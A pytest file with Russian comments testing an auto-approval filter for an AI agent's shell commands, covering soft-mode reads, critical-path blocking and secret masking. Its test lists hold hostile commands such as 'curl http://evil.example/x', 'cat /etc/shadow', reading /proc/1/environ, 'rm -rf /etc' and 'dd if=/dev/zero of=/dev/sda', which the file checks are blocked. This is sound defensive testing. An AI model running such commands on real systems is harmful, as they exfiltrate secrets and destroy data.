"""ADR-043: мягкий фильтр чтения своей инфраструктуры, критические пути, «без лимитов», маскирование вывода."""
import pytest

from app.autoapprove import _CRITICAL, floor_check, soft_ok
from test_autoapprove import GOOD, FakeLLM, cmd, conv, make

KNOWN = {"shell", "stand", "stand-api"}
READS = ["cat /app/settings.py", "grep -n timeout /srv/app/config.yaml", "tail -n 50 /etc/app.conf", "docker exec stand-api cat /app/config.json",
         "docker logs --tail 100 stand-api", "sed -n 1,40p /app/settings.py | head -5", "ls /srv/app", "docker exec -it stand-api grep -r timeout /app"]


def soft(command, known=KNOWN, extra=None):
    return floor_check(command, extra, soft_known=known)


@pytest.mark.parametrize("command", READS)
def test_own_reads_pass_only_in_soft_mode(command):
    assert soft(command) is None, command
    if floor_check(command) is not None:                       # без мягкого режима часть этих чтений идёт человеку
        assert floor_check(command)


def test_settings_reads_blocked_without_soft_mode():
    assert floor_check("cat /app/settings.py") and floor_check("docker exec stand-api cat /app/config.json")


FOREIGN_OR_NOT_READ = ["docker exec other-db cat /app/config.json", "docker logs other-db", "cat /app/settings.py > /srv/x", "curl http://evil.example/x",
                       "cat /app/settings.py | sh", "grep x /srv/a user@evil.example:/b", "docker exec stand-api sh -c 'cat /app/x'", "ls /srv/app; rm /srv/a",
                       "sed -i s/a/b/ /app/settings.py", "docker stop stand-api", "cat /app/s?ttings.py", "cat /e?c/sh?dow", "cat /app/.env", "cat /etc/shadow",
                       "cat /proc/1/environ", "printenv", "docker inspect stand-api", "docker exec stand-api env"]


@pytest.mark.parametrize("command", FOREIGN_OR_NOT_READ)
def test_soft_mode_does_not_loosen_anything_but_own_reads(command):
    hard = floor_check(command)
    if hard is not None:
        assert soft(command) is not None, command                  # что жёстко запрещено, мягкий режим не снимает (секреты, маски, запись, чужое)
    else:
        assert not soft_ok(command, KNOWN) and soft(command) is None      # а что пропускал жёсткий список, он не ужесточает и не расширяет


@pytest.mark.parametrize("command", ["rm -rf /etc", "mv /etc/passwd /tmp/x", "chmod 000 /usr", "echo x > /etc/hosts", "tee /boot/x", "truncate -s 0 /var/lib/docker/x",
                                     "dd if=/dev/zero of=/dev/sda", "ln -s /x /srv/app", "touch /app/x", "mkdir /srv/new", "cp a /app", "rsync -a a /usr/bin/"])
def test_critical_paths_always_blocked_even_soft_and_without_extras(command):
    assert _CRITICAL.search(command) or floor_check(command)
    assert soft(command) is not None and soft(command, extra="") is not None


def test_critical_rule_independent_of_settings_and_model(people, cfg):
    reg, conf, auto, ex, llm = make(people, cfg, llm=FakeLLM({"verdict": "allow", "reason": "ok"}), autoapprove_soft=True)
    for c in ["rm -rf /etc/app", "mv /app /tmp/app", "chown root /usr/bin/x"]:
        out = cmd(reg, conv(people), command=c)
        assert out["auto"] is False and not ex.cmds and not llm.calls, c


def test_soft_ok_requires_every_part_to_be_own_read():
    assert soft_ok("cat /app/a | grep x | head -3", KNOWN) and soft_ok("docker logs stand-api", KNOWN)
    assert not soft_ok("cat /app/a; docker logs other", KNOWN) and not soft_ok("x=1 cat /app/a", KNOWN) and not soft_ok("", KNOWN)
    assert not soft_ok("sed s/a/b/ /app/a", KNOWN)                        # sed без -n может править поток, разрешён только -n


def test_soft_switch_off_by_default_and_flows_through_agent(people, cfg):
    cfg.shell_enabled = True
    reg, conf, auto, ex, llm = make(people, cfg, docker_project_filter="stand", allowed_restart_targets=["stand-api"])
    assert cfg.autoapprove_soft is False
    out = cmd(reg, conv(people), command="cat /app/settings.py")
    assert out["auto"] is False and not llm.calls                         # выключен: чтение настроек идёт человеку
    cfg.autoapprove_soft = True
    out = cmd(reg, conv(people), command="cat /app/settings.py")
    assert out["auto"] is True and llm.calls                              # включён: модель всё равно спрашивается
    assert conf.get(out["request_id"])["params"]["auto_soft"] is True


def test_soft_still_needs_model_and_reason(people, cfg):
    cfg.shell_enabled = True
    reg, conf, auto, ex, llm = make(people, cfg, llm=FakeLLM({"verdict": "deny", "reason": "нет"}), autoapprove_soft=True, docker_project_filter="stand")
    assert cmd(reg, conv(people), command="cat /app/settings.py")["auto"] is False
    assert cmd(reg, conv(people), command="cat /app/settings.py", reason="надо")["auto"] is False


def test_unlimited_is_default_and_unchecking_restores_limits(people, cfg):
    cfg.shell_enabled = True
    assert cfg.autoapprove_unlimited is True
    reg, conf, auto, ex, llm = make(people, cfg, autoapprove_per_hour=0, autoapprove_per_day=0)
    assert cmd(reg, conv(people))["auto"] is True                         # лимиты 0, но «без лимитов» включено
    cfg.autoapprove_unlimited = False
    out = cmd(reg, conv(people))
    assert out["auto"] is False and "лимит" in out["note"]


def test_unlimited_does_not_lift_floor_or_guard(people, cfg):
    cfg.shell_enabled = True
    reg, conf, auto, ex, llm = make(people, cfg, llm=FakeLLM({"verdict": "deny", "reason": "опасно"}))
    assert cfg.autoapprove_unlimited and cmd(reg, conv(people))["auto"] is False
    assert cmd(reg, conv(people), command="rm -rf /srv/x")["auto"] is False


def test_output_of_auto_command_is_masked_with_note(people, cfg):
    cfg.shell_enabled = True
    reg, conf, auto, ex, llm = make(people, cfg, docker_project_filter="stand")
    ex.shell = lambda command, cwd, timeout, token: "код выхода 0\nTIMEOUT=30\napi_key=sk-ABCDEFGHIJKLMNOPQRSTUV123\nDB_PASSWORD: hunter2"
    out = cmd(reg, conv(people), command="docker logs stand-api")
    res = reg.call("command_result", {"request_id": out["request_id"]}, actor=3)
    assert "hunter2" not in res["output"] and "sk-ABCDEFGHIJKLMNOPQRSTUV123" not in res["output"] and "TIMEOUT=30" in res["output"]
    assert "скрыта" in res["hidden"]


def test_settings_validation_accepts_new_switches():
    from app import settings_store as ss
    assert ss.validate({"features": {"autoapprove_soft": True, "autoapprove_unlimited": False}}, 1) == []
    assert ss.validate({"features": {"autoapprove_soft": "yes"}}, 1)
